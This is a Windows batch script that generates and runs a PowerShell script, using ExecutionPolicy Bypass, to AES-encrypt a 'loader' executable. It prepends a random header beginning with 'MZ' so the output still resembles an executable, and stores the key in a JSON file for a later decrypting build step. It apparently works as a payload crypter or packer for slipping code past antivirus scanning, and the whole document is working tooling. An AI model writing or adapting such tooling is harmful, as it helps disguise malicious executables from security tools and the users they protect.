@echo off
echo === Encrypt 123.exe on disk ===

set "EXTRA_DIR=%~dp0"

if not exist "%EXTRA_DIR%123_src.exe" (
  echo ERROR: 123_src.exe not found - copy plain loader.exe there first
  pause
  exit /b 1
)

set "PS1=%TEMP%\enc_payload.ps1"

echo $src = '%EXTRA_DIR%123_src.exe'                                               > "%PS1%"
echo $dst = '%EXTRA_DIR%123.exe'                                                   >> "%PS1%"
echo $keyFile = '%EXTRA_DIR%payload_key.json'                                      >> "%PS1%"
echo $rng = [Security.Cryptography.RandomNumberGenerator]::Create()                >> "%PS1%"
echo $key = New-Object byte[] 32                                                    >> "%PS1%"
echo $iv  = New-Object byte[] 16                                                    >> "%PS1%"
echo $rng.GetBytes($key)                                                            >> "%PS1%"
echo $rng.GetBytes($iv)                                                             >> "%PS1%"
echo $aes = [Security.Cryptography.Aes]::Create()                                  >> "%PS1%"
echo $aes.Key = $key                                                                >> "%PS1%"
echo $aes.IV  = $iv                                                                 >> "%PS1%"
echo $aes.Mode = [Security.Cryptography.CipherMode]::CBC                           >> "%PS1%"
echo $aes.Padding = [Security.Cryptography.PaddingMode]::PKCS7                     >> "%PS1%"
echo $plain = [IO.File]::ReadAllBytes($src)                                         >> "%PS1%"
echo $enc = $aes.CreateEncryptor().TransformFinalBlock($plain, 0, $plain.Length)   >> "%PS1%"
echo $header = New-Object byte[] 64                                                 >> "%PS1%"
echo $rng.GetBytes($header)                                                         >> "%PS1%"
echo $header[0] = 0x4D                                                              >> "%PS1%"
echo $header[1] = 0x5A                                                              >> "%PS1%"
echo $out = $header + $enc                                                          >> "%PS1%"
echo [IO.File]::WriteAllBytes($dst, $out)                                           >> "%PS1%"
echo $k = [Convert]::ToBase64String($key)                                           >> "%PS1%"
echo $i = [Convert]::ToBase64String($iv)                                            >> "%PS1%"
echo $cfg = [pscustomobject]@{key=$k; iv=$i} ^| ConvertTo-Json -Compress           >> "%PS1%"
echo [IO.File]::WriteAllText($keyFile, $cfg)                                        >> "%PS1%"
echo Write-Host ('Encrypted ' + $plain.Length + ' bytes in, ' + $out.Length + ' bytes out') >> "%PS1%"

powershell -NoProfile -ExecutionPolicy Bypass -File "%PS1%"
if errorlevel 1 (
  echo ERROR: encryption failed
  pause
  exit /b 1
)

echo.
echo Done. 123.exe is now encrypted on disk.
echo Run build_and_pack.bat to rebuild with decryption.
pause
